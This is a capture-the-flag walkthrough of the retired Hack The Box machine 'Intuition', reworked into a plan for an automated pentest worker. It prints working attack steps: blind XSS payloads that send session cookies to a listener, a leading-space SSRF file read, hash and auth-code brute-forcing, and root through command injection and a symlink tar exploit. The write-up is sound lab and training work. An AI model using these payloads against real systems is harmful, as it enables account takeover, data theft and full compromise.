# Intuition: two stolen cookies, one space, and a root-run installer

Hack The Box · Hard · Linux · Retired 14 Sep 2024 · Official walkthrough by ctrlzero, 23 Aug 2024 · Box by kavigihan · Cross-checked with 0xdf's write-up

A file-compression company runs a bug-report site, and its developers and admins really do open every report, in a browser, with session cookies JavaScript can read. Steal a developer's cookie, push your report up to the admins, and steal theirs. The admin dashboard has a "make a PDF of this URL" tool that a single leading space turns into a file reader. The source code it leaks holds an FTP login, the FTP holds an SSH key and its passphrase, the IDS logs hold another user's password, and that user may run a buggy Ansible helper as root.

1. Stage 0  
   **Recon**  
   4 vhosts, your own account
2. Stage 1  
   **webdev cookie**  
   blind XSS on the review bot
3. Stage 2  
   **admin cookie**  
   raise priority, XSS again
4. Stage 3  
   **File read**  
   " file://" beats the URL check
5. Stage 4  
   **dev_acc**  
   FTP key + passphrase → SSH
6. Stage 5-6  
   **lopez + code**  
   IDS logs, cracked hash, FTP
7. Stage 7  
   **root**  
   sudo runner2 install

[The chain](#chain) [Why this box](#why-this-box) [Three ideas](#primer) [0 Recon](#stage-0) [1 webdev](#stage-1) [2 admin](#stage-2) [3 File read](#stage-3) [4 dev_acc](#stage-4) [5 lopez](#stage-5) [6 Auth code](#stage-6) [7 root](#stage-7) [Sources disagree](#sources) [Worker fit](#worker-fit) [Questions](#questions) [Task Scope](#scope) [Glossary](#glossary)

## The whole chain on one picture

Read it like a snake: left to right, down, right to left, down, left to right. Every arrow is one thing you learn or take.

On a phone the picture scrolls sideways. The two red arrows are the only real callbacks in the chain, and they are the whole puzzle for our worker (see [Worker fit](#worker-fit)).

## Why this box

Intuition is the closest Hack The Box machine to report 2, the one we hadn't covered yet, and it repeats report 3 three times over.

Report 2 **Session cookie = account takeover** (HackerOne #745324). There, a staff member's session cookie leaked and whoever held it simply *was* that staff member: no password, no second factor. Stages 1 and 2 are the same idea, twice. The cookie isn't marked HttpOnly, so any JavaScript on the page can read it, and pasting it into your browser makes you the developer, then the admin.

Report 3 **Leaked secrets** (like the inDrive Jira token). Stage 3 finds an FTP password written into the source code. Stage 4 finds an SSH key sitting next to a note with its passphrase. Stage 5 finds a password in IDS logs. Stage 6 finds most of an auth code in a script comment.

Bonus classes, not in the five reports: SSRF with a URL-filter bypass (stage 3), command injection and a tar symlink bug in a root-run tool (stage 7).

### What runs on the box

Only SSH (22) and Nginx (80) face the outside. The rest is local or inside Docker:

| comprezzor.htb | the compression site (upload a file, get .xz back) |
| --- | --- |
| auth. | register and log in; sets the `user_data` cookie for all of `.comprezzor.htb` |
| report. | submit a bug report |
| dashboard. | webdev and admin view of reports, backup, PDF tool |
| 172.21.0.2 | the Flask web app container (runs as root inside it) |
| 172.21.0.4:4444 | Selenium Grid with Chrome: the "developer" and "admin" bots |
| 127.0.0.1:21 | FTP (pyftpdlib), called `ftp.local` by the app |
| suricata | an IDS logging network traffic, logs world-readable |

From 0xdf's netstat and process list; addresses may differ on your instance.

## Primer: three ideas this box rests on

### 1. Blind XSS against a review bot

You never see your report again, but a person (here a bot driving Chrome) opens it in the dashboard. If the app prints your text as HTML, your `<script>` runs in *their* browser, with *their* cookie. Because `user_data` has no HttpOnly flag, `document.cookie` hands it over.

"Blind" means you only learn it worked when something comes back to you. That is the callback problem.

### 2. One space beats the URL check

The PDF tool checks your URL with Python's `urlparse` and refuses `file://` and the site's own hosts. In Python before 3.11.4, `urlparse(" file:///etc/passwd")` with a leading space returns an empty scheme, so the check sees nothing to block. The fetcher (`urllib`) strips the space and opens the file anyway.

### 3. A root tool that trusts a file name

`runner2` runs as root through sudo and installs an Ansible role from a tar file you name. It checks that the file really is a tar, then pastes the name into a shell command. A file called `x.tar;id` passes the check and runs `id` as root. The official route uses a second bug instead: a tar with a symlink that writes outside the roles folder (CVE-2023-5115).

Stage 0 · Recon

You gain: the map, four vhosts and a normal account

Identity: a user you register yourself, role `user`.

**The weakness:** nothing yet, but read the "About Reports" page closely. It says every report is reviewed by developers, and serious ones are escalated to administrators. That sentence is the whole foothold.

1. Scan: only 22 (OpenSSH 8.9p1) and 80 (nginx 1.18.0). Port 80 redirects to `comprezzor.htb`.
2. Fuzz the Host header for subdomains: `auth`, `report`, `dashboard`.
3. Register on `auth.`, log in, land back on `report.` with the report form.
4. Look at your cookie: `user_data` is base64 of a small JSON (`user_id`, `username`, `role`) plus `|` and a signature. It is set for `.comprezzor.htb` (every subdomain) and is **not** HttpOnly.

```
nmap -p- --min-rate=1000 -sV <box-ip>               # 22 ssh, 80 nginx
echo "<box-ip> comprezzor.htb auth.comprezzor.htb report.comprezzor.htb dashboard.comprezzor.htb" | sudo tee -a /etc/hosts

ffuf -u http://<box-ip>/ -H 'Host: FUZZ.comprezzor.htb' \
  -w <subdomain-wordlist> -fs 178                     # auth, dashboard, report

echo '<user_data value>' | base64 -d
# {"user_id": 6, "username": "you", "role": "user"}|<signature>
```

You can't edit the JSON: the signature part stops it. So the only way to another role is to take someone else's cookie. The `session` cookie next to it is just Flask flash messages; ignore it.

Stage 1 · Blind XSS

You gain: the developer's cookie (adam, role webdev)

Report 2

Identity: adam as `webdev` on the dashboard.

**The weakness:** the dashboard shows report titles and descriptions as raw HTML, and a bot opens each new report within a minute or so. Your script runs in the bot's browser and reads its cookie.

1. Submit a report with an XSS payload in **both** the title and the description (0xdf did this to see which field fires; both did).
2. The walkthrough's payload sends `document.cookie` to a listener on your machine. The bot's request arrives with `Referer: http://dashboard.comprezzor.htb/`.
3. Decode it: user 2, adam, role `webdev`.
4. Replace your `user_data` with it and open `dashboard.comprezzor.htb`: you see everyone's reports.

```
# walkthrough method: needs a listener (a callback)
nc -lvnp 8000
<script>var i=new Image;i.src="http://<your-ip>:8000/?c="+document.cookie;</script>

# 0xdf's version, fires even where <script> is filtered
<img src="http://<your-ip>/x.png" onerror="fetch('http://<your-ip>/c?'+document.cookie)">

curl -b 'user_data=<webdev-cookie>' http://dashboard.comprezzor.htb/
```

#### This is the step our worker can't do as written

The cookie travels from the box *to you*. Our ARTEX worker has no inbound port, so nothing can reach it. [Worker fit](#worker-fit) lays out two ways round it.

Stage 2 · Escalate the ticket

You gain: the admin's cookie

Report 2

Identity: `admin` on the dashboard, with two extra buttons.

**The weakness:** a webdev can mark any ticket "high priority", and high-priority tickets get opened by a second bot, the admin. It runs the same unsafe page, so your same payload fires again, this time with the admin's cookie.

1. Submit a fresh XSS report. Tickets are processed and deleted quickly, so move fast.
2. As webdev, open it in the dashboard and press **Set High Priority** (priority becomes 1).
3. Within a minute the admin bot opens it and the second cookie arrives: user 1, admin, role `admin`.
4. Swap it in. The dashboard now shows **Create a backup** and **Create PDF Report**.

```
# same listener, same payload, new ticket
echo '<admin-cookie>' | base64 -d
# {"user_id": 1, "username": "admin", "role": "admin"}|<signature>
```

The official write-up calls the foothold "CSRF": the bot does privileged things just by loading your text. Either way, the race matters. For a worker, submitting and raising priority belong in one short script, not two slow steps.

Stage 3 · SSRF to file read

You gain: any file the web app can read, and its source

Report 3 bonus: SSRF

No new identity, but now you can read how everything works.

**The weakness:** **Create PDF Report** fetches any URL you give it and returns a PDF of the page. The fetcher identifies as `Python-urllib/3.11`, which has CVE-2023-24329 (see the primer): a leading space slips past the scheme and host check.

1. Give it your own URL once: the request shows the `Python-urllib/3.11` user agent (and even the admin cookie). `file:///etc/passwd` and the site's own hosts are refused.
2. Submit the same thing with a leading space. The PDF now holds `/etc/passwd`.
3. `/proc/self/cmdline` shows `python3 /app/code/app.py`. `app.py` imports four blueprints: index, report, auth, dashboard.
4. Read `/app/code/blueprints/dashboard/dashboard.py`. Its `/backup` route zips the app and uploads it with a hard-coded FTP login for `ftp_admin` at `ftp.local`.

```
# in the "Report URL" field, note the space before file:
" file:///etc/passwd"
" file:///proc/self/cmdline"
" file:///app/code/app.py"
" file:///app/code/blueprints/dashboard/dashboard.py"

# why it works (Python 3.11.3)
>>> urlparse("file:///etc/passwd").scheme     # 'file'  -> blocked
>>> urlparse(" file:///etc/passwd").scheme    # ''      -> allowed

pdftotext report_<n>.pdf -                       # read the result as text
```

#### Rabbit hole: CVE-2022-35583

The PDF is made by `wkhtmltopdf 0.12.6`, and searching for it finds an SSRF bug in it. 0xdf flags this as a dead end: the useful bug is in the Python fetcher, not the PDF renderer. Also skip **Create a backup** (it only uploads to FTP) and the admin password hash later (it doesn't crack).

Reading through PDFs is clumsy: line breaks get lost, so source code comes out as one long line. 0xdf re-added the whitespace by hand.

Stage 4 · First shell

You gain: SSH as dev_acc and user.txt

Report 3

Identity: `dev_acc` on the host, by SSH key.

**The weakness:** FTP isn't open to you, but the PDF tool will speak `ftp://` too (with the same space trick). The FTP share holds an encrypted SSH key, and right next to it a welcome note with the key's passphrase.

1. List the share through the PDF tool: `private-8297.key`, `welcome_note.pdf`, `welcome_note.txt`.
2. Read `welcome_note.txt` (passphrase, and it mentions adam) and the key. Rebuild the key's line breaks.
3. SSH as adam fails. The key's comment names its real owner: `dev_acc@local`.
4. SSH in as dev_acc and read `user.txt`.

```
" ftp://ftp_admin:<ftp-pass>@ftp.local/"
" ftp://ftp_admin:<ftp-pass>@ftp.local/welcome_note.txt"
" ftp://ftp_admin:<ftp-pass>@ftp.local/private-8297.key"

ssh-keygen -y -f key.pem          # official: prints the public key, comment dev_acc@local
ssh-keygen -p -f key.pem          # 0xdf: strips the passphrase and shows the comment
ssh -i key.pem dev_acc@comprezzor.htb
cat ~/user.txt
```

For a worker, strip the passphrase first (`ssh-keygen -p -P '<passphrase>' -N '' -f key.pem`) so every later SSH call is non-interactive.

Stage 5 · Read the logs

You gain: lopez's password and shell

Report 3

Identity: `lopez`, in the `sys-adm` group, with one sudo rule.

**The weakness:** Suricata (an IDS) records FTP traffic, and FTP sends passwords in clear text. Its logs are readable by everyone, so an old FTP login by lopez sits there with the password in it.

1. Look for logs you can read. `/var/log/suricata` stands out.
2. `/etc/suricata/rules/ftp-events.rules` has a custom rule for FTP logins (newer date than the stock rules).
3. Search the compressed `eve.json.*.gz` files for `lopez` (or FTP/Login lines). The FTP `USER` and `PASS` events give the password.
4. Switch to lopez, or SSH in as lopez directly.

```
find /var/log -type f -perm -o=r 2>/dev/null
cat /etc/suricata/rules/ftp-events.rules
zgrep -i lopez /var/log/suricata/*.gz           # 0xdf, one line
# official: cp the .gz files to /tmp, gunzip, grep "FTP\|Login" -A1 -B1

ssh lopez@comprezzor.htb                         # or: su lopez
sudo -l    # (ALL : ALL) /opt/runner2/runner2
```

The two write-ups found it in different file numbers (`eve.json.8` vs `eve.json.7.gz`) because logs rotate. Search them all. Stages 5 and 6 can be done in either order; both start from dev_acc.

Stage 6 · The auth code

You gain: the full auth code that runner2 asks for

Report 3

No new shell. adam's password works only for FTP.

**The weakness:** the app's user database is readable and adam's password is in rockyou. adam's FTP folder holds an older version of the root tool, its source code and a test script with the auth code written in a comment, last four characters starred out. The source holds the code's MD5, so four characters is an easy brute force.

1. Open `/var/www/app/blueprints/auth/users.db` with sqlite3: two Werkzeug hashes, admin and adam.
2. Crack adam's with hashcat mode 30120 and rockyou. admin's doesn't crack.
3. The password fails for SSH but works for FTP as adam on localhost. Get `backup/runner1/`: `run-tests.sh`, `runner1`, `runner1.c`.
4. `runner1.c` compares the MD5 of your code to a fixed hash. Try the 36⁴ endings (digits and capitals) in Python until one matches.

```
sqlite3 /var/www/app/blueprints/auth/users.db 'select * from users;'
hashcat -m 30120 hash.txt rockyou.txt            # Python Werkzeug SHA256

ftp adam@localhost                                # cd backup/runner1, get the 3 files

python3 - <<'EOF'
import hashlib, itertools, string
known = "<md5-from-runner1.c>"; prefix = "<first-8-from-run-tests.sh>"
for c in itertools.product(string.digits + string.ascii_uppercase, repeat=4):
    if hashlib.md5((prefix + "".join(c)).encode()).hexdigest() == known:
        print(prefix + "".join(c)); break
EOF
```

dev_acc can't use the code yet: `runner1 list` says permission denied, because `/opt/playbooks` and `/opt/runner2` belong to the `sys-adm` group. lopez is in it.

Stage 7 · Root

You gain: root, and root.txt

bonus: command injection

Identity: root, through `sudo /opt/runner2/runner2`.

**The weakness:** `runner2` takes a JSON file and, for `install`, hands your `role_file` to `ansible-galaxy` (version 2.10.8) as root. Two bugs: the file name goes into a shell command unquoted, and that Ansible version follows symlinks inside a role's tar.

1. Work out the JSON. The error messages and `strings runner2` give the keys: `run` holding `action` (list, run, install), `num` as a number for run, `role_file` for install, and `auth_code` at the **top** level, not inside `run`. The official write-up reverse-engineers this in Ghidra.
2. `list` shows one playbook, `apt_update.yml`. `run` only accepts a number for playbooks you can't write, so it's no use.
3. `install` wants a real tar file.

```
{"run": {"action": "install", "role_file": "<tar-name>"}, "auth_code": "<auth-code>"}
```

### Route A: a semicolon in the file name (0xdf)

Make any tar, copy it to a name ending in `;` plus a command, and point `role_file` at it. The tar check passes because the file exists and is a tar; the shell then splits at `;` and runs your command as root. Output prints right there.

```
tar -cf x.tar some.json
cp x.tar 'x.tar;id'
# role_file: "/tmp/x.tar;id"   -> prints uid=0(root)
sudo /opt/runner2/runner2 /tmp/x.json
```

A file name can't contain `/`, so the command after `;` can't either. 0xdf used `bash` for a root shell. Without a terminal, our plan is to write a small script in the same folder and run `sh script.sh` after the `;` (untested).

### Route B: CVE-2023-5115, the official route

Ansible's own test for the fix shows how to build a role tar that contains a symlink pointing outside the roles folder, plus a file of the same name. Installing it as root writes your file through the symlink, for example your public key into `/root/.ssh/authorized_keys`. Then SSH in as root.

1. Use a **relative** `role_file` (`./x.tar`). An absolute path fails with "the specified roles path exists and is not a directory".
2. The tar keeps its owner, so a tar built by lopez writes a lopez-owned file. The write-ups built it on a machine where they were root. Our plan: set owner root and mode 0600 in the tar headers with Python's `tarfile`, which needs no root (untested).
3. You can't install the same name twice: rename the tar for each try.

```
python3 create-role-archive.py priv.tar my_key.pub /root/.ssh/authorized_keys
# role_file: "./priv.tar", then:
ssh -i my_key root@comprezzor.htb
```

## Where the two write-ups differ

Both tell the same story. These are the spots where they part ways, and which way suits our worker.

| Step | Official (ctrlzero) | 0xdf | For our worker |
| --- | --- | --- | --- |
| XSS payload | `<script>` with an Image request | `<img onerror=fetch()>` in title and description | Either; both need a way to get the cookie back. |
| Name of the foothold | "CSRF" | XSS cookie grab | Same mechanism: the bot acts on your text. |
| Key owner | `ssh-keygen -y` | `ssh-keygen -p` (also strips passphrase) | 0xdf's: no prompt on later SSH calls. |
| Order after dev_acc | adam's FTP first, then logs | logs (lopez) first, then adam | Either. |
| Finding lopez | gunzip and grep "FTP\\\|Login" | `zgrep -i lopez` | 0xdf's: one command. |
| Reading runner2 | sends it to your machine with nc, Ghidra | `strings` and trial runs | `strings` on the box: no transfer, no GUI. |
| Root | CVE-2023-5115 symlink tar, fetched from your web server | command injection first, symlink tar second | Route A: no file to move, output inline. |
| Beyond root | not covered | unintended root through the Selenium bot container (VNC, then raw disk) | Skip. Long and fragile. |

Small typo in both: the sudo rule is `/opt/runner2/runner2`, though the text says `/opt/runner/runner2` once.

## Worker fit

Our worker runs as uid 10001, connects out through the SOCKS proxy, and can never be connected to. Here's each stage against that.

### What we know for sure (from our notes and ARTEX's docs)

- The worker container runs as uid 10001, read-only, with all capabilities dropped. It can only connect out, through the SOCKS proxy. Nothing can connect in. (SANDBOX.md, checked Dec 17)
- The egress proxy denies by default. Private addresses (10.x, 172.x, 192.168.x) are blocked unless added to Task Scope, and an entry matches exactly: an IP doesn't cover a hostname. (Freelancer run)
- Tools on the Codespace host or in the main ARTEX container are invisible to the worker. Only what's baked into `artex-worker:local` counts.
- The Codespace sits on the HTB VPN through `tun0` (10.10.14.104 on Dec 17; it can change after a reconnect).
- Tools confirmed in the worker image by earlier checks: nmap, ffuf, nc, python3, curl, ssh, sqlite3, hashcat, git-dumper, jwt_tool, wfuzz.

Everything else on this page about the worker is either a plan marked untested or a question below for your Codespace Claude Code.

| Stage | Walkthrough method | Needs a callback? | Route for our worker |
| --- | --- | --- | --- |
| 0 | nmap, ffuf Host fuzz, register | No | Works as written (curl for the forms). |
| 1 | XSS sends the webdev cookie to your listener | Yes | Plan A or Plan B below. |
| 2 | Raise priority, XSS sends the admin cookie | Yes | Same plan. Script the submit and the priority change together to win the race. |
| 3 | Point the PDF tool at your web server to see the user agent | Optional | Skip the test. Name the CVE in the hints and go straight to `" file:///etc/passwd"`. The PDF comes back in the HTTP response. |
| 4 | `ftp://` through the PDF tool, SSH with the key | No | Works: SSH is the worker connecting out. Reading the PDFs depends on Q1. |
| 5 | Read logs, `su lopez` | No | SSH as lopez instead: `su` wants a terminal. A password SSH with no prompt depends on Q2. |
| 6 | sqlite3, hashcat, FTP as adam on localhost | No | Run sqlite3 and FTP on the box over SSH; crack on the worker (Q3, Q4). |
| 7 | nc runner2 back to you; wget the tar from your server | Yes | Use `strings` on the box. Root with Route A: nothing to move. For Route B, upload the tar with `scp` (outbound) or build it on the box. |

### The cookie problem: two ways round it

Stages 1 and 2 are the only real blocker. Everything else has a clean outbound route. The bot's browser can only reach things on the box's own network and the HTB VPN, never the internet.

### Plan A: a catcher outside the sandbox (my pick)

Before the task, run a tiny web listener on the Codespace itself, on its HTB VPN address (`tun0`, 10.10.14.x). The XSS sends the cookie there, which is inbound to the Codespace, not to the worker. The listener saves every request and also serves that log back. The worker then fetches the log, an outbound request, once the Codespace address and port are added to Task Scope.

**Good:** it follows the walkthrough, with no guessing about the cookie. **Cost:** one helper process you or the Codespace helper start, and one extra scope entry. Nothing in the worker sandbox changes. **Not yet confirmed:** that the box can reach the Codespace on `tun0` (Q8), that the proxy lets the worker read a scoped 10.10.14.x address (Q9), and whether ARTEX already ships a catcher (Q7: the repo has an `oob` folder).

What others do: bug bounty hunters catch blind XSS with an out-of-band catcher they run, such as Burp Collaborator, interactsh or XSS Hunter. This is our own small version of that. Untested on our setup.

### Plan B: smuggle the cookie through the app (no catcher)

The XSS makes the bot leak the cookie one character at a time through something the worker *can* check. The best candidate: the bot registers accounts on `auth.` such as `leak-1`, `leak-2`, each with a password that is one hex digit of the cookie. The worker then tries the 16 possible passwords for each account; the login that works reveals that digit. Most of the cookie is guessable JSON, so only the 64-character signature truly needs leaking: about 500 login tries.

**Good:** fully inside the worker's own reach. **Risks:** the register form may have a CSRF token or a password rule that breaks it, the bot may close the page before the loop finishes, and it fills the app with junk accounts.

Our idea, not in either write-up. Untested.

A shortcut for either plan: once you hold the webdev cookie, the same XSS running as webdev could press "Set High Priority" on its own ticket, so the admin bot opens it without a second manual step. You still need the admin cookie back, so it saves a step, not the catcher.

### Tools the worker needs

| Tool | Used in | On our worker? |
| --- | --- | --- |
| nmap, ffuf, curl, python3 | 0-3, 6 | Confirmed (baseline check, Dec 17). |
| ssh, ssh-keygen, scp | 4-7 | ssh confirmed (Bolt tool check, Dec 23). ssh-keygen and scp usually ship with it: Q6. |
| hashcat | 6 | Confirmed. Mode 30120 support: Q3. |
| rockyou, readable by uid 10001 | 6 | Was broken (file mode 600); the fix was in the pending rebuild, not yet confirmed landed: Q4. |
| pdftotext, or a Python PDF reader | 3-4 | Unknown: Q1. Needed to read every result of the PDF tool. |
| sshpass, or Python paramiko | 5, 7 | Unknown: Q2. Needed to SSH as lopez with a password and no prompt. |
| a subdomain wordlist | 0 | Unknown: Q5. The hints can name the three vhosts, so this can be skipped. |
| sqlite3, zgrep, ftp, strings, sudo | 5-7 | Not needed on the worker: these run on the box over SSH. |
| Ghidra | 7 | Not needed: `strings` and trial runs are enough. |

### Questions for your Codespace Claude Code

Each one is checked with one command in the Codespace (`/workspaces/ARTEX`). Paste the answers back and I'll settle the plan and the tools before we write the task.

| # | Question | Command |
| --- | --- | --- |
| Q1 | Can the worker read a PDF as text? | `docker run --rm artex-worker:local sh -c 'command -v pdftotext; python3 -c "import pypdf" && echo pypdf'` |
| Q2 | Can the worker SSH with a password and no prompt? | `docker run --rm artex-worker:local sh -c 'command -v sshpass; python3 -c "import paramiko" && echo paramiko'` |
| Q3 | Does the worker's hashcat know mode 30120 (Werkzeug)? | `docker run --rm artex-worker:local sh -c 'hashcat --version; hashcat -hh \| grep 30120'` |
| Q4 | Did the rockyou fix land, readable by the worker user? | `docker run --rm artex-worker:local sh -c 'id; for f in $(find / -name "rockyou*" 2>/dev/null); do ls -l $f; head -c1 $f >/dev/null && echo READABLE $f; done'` |
| Q5 | Is there a subdomain wordlist in the image? | `docker run --rm artex-worker:local sh -c 'find / -path "*DNS*" -name "*subdomains*" 2>/dev/null \| head'` |
| Q6 | Are ssh-keygen and scp there next to ssh? | `docker run --rm artex-worker:local sh -c 'command -v ssh ssh-keygen scp'` |
| Q7 | Does ARTEX already have an out-of-band catcher (there's an `oob` folder)? | `ls /workspaces/ARTEX/oob && grep -ril "oob\\|out-of-band\\|interactsh" /workspaces/ARTEX/docs \| head` |
| Q8 | Can the box reach the Codespace on tun0? (needs the box up) | `ip -4 addr show tun0`, then `python3 -m http.server 8000 --bind <tun0-ip>` and submit one test report pointing at it; a hit means yes. |
| Q9 | Do the docs allow the worker to reach a scoped 10.10.14.x address (the Codespace itself)? | `grep -n -i "rfc1918\\|private\\|10\.\\|loopback\\|host" /workspaces/ARTEX/docs/SANDBOX.md \| head -40` |

No reverse shell or bind shell is needed anywhere: SSH gives every shell. The only inbound traffic in the whole box is the two cookie callbacks.

## Task Scope and egress entries

Remember the gotcha from Freelancer: an IP entry doesn't cover a hostname, so every vhost needs its own Domain/Host entry.

| Entry | Type | Why |
| --- | --- | --- |
| `<box-ip>` ports 22, 80 | IP | SSH and the web apps |
| `comprezzor.htb` | Domain/Host | main site |
| `auth.comprezzor.htb` | Domain/Host | register, log in (and Plan B's oracle) |
| `report.comprezzor.htb` | Domain/Host | submit the XSS report |
| `dashboard.comprezzor.htb` | Domain/Host | priority button, PDF tool |
| Codespace `tun0` address + catcher port | IP | Plan A only: the worker reads the catcher's log |

Not needed: `ftp.local`, 127.0.0.1:21, 172.21.0.x, Selenium on 4444. The box reaches those itself, through the PDF tool or your SSH session.

## Glossary

Session cookie

A value the site gives you after login and checks on every request. Whoever holds it is you, as far as the site knows.

HttpOnly

A cookie flag that hides the cookie from JavaScript. Missing here, so `document.cookie` can read `user_data`.

Cookie domain

`.comprezzor.htb` means the cookie is sent to every subdomain, so one login works on report, dashboard and auth.

Blind XSS

Cross-site scripting that fires somewhere you can't see, like an admin panel. You only learn it worked when it reports back.

Review bot (Selenium)

A script driving a real Chrome browser to play the developer and admin who open reports.

Callback / out-of-band

The target connecting back to you. Our worker can't receive one, which is why stages 1-2 need Plan A or B.

SSRF

Server-side request forgery: making the server fetch a URL for you, here including `file://` and `ftp://`.

CVE-2023-24329

Python's `urlparse` before 3.11.4 mis-reads URLs that start with a space, so scheme and host checks see nothing.

wkhtmltopdf

The tool that turns the fetched page into a PDF. Its own CVE-2022-35583 is a rabbit hole on this box.

/proc/self/cmdline

A Linux file that shows the command line of the process reading it. Tells you where the app lives.

Flask blueprint

A way to split a Flask app into parts. Each import in `app.py` points you to another source file to read.

ssh-keygen -y / -p

`-y` prints the public key (with the owner's comment); `-p` changes or removes a key's passphrase.

Werkzeug hash, mode 30120

Flask's default password hash format (`sha256$salt$hash`). hashcat calls it mode 30120.

Suricata, eve.json

An intrusion detection system. `eve.json` is its event log, and it captured clear-text FTP logins.

sudo -l

Lists what your user may run as root. lopez may run one binary.

Ansible role, ansible-galaxy

A packaged set of automation tasks, installed from a tar with `ansible-galaxy`.

Command injection

Text you control ends up inside a shell command, so a `;` starts a command of your own.

CVE-2023-5115

An Ansible bug where a symlink inside a role's tar lets the install write a file anywhere the installer can.

Built from the official Hack The Box walkthrough for Intuition (ctrlzero, 23 Aug 2024), text and screenshots, and cross-checked with 0xdf's write-up (14 Sep 2024). Passwords, the auth code and cookies are replaced with placeholders such as \<ftp-pass> and \<auth-code>. Notes marked "our plan" or "untested" are not in either write-up.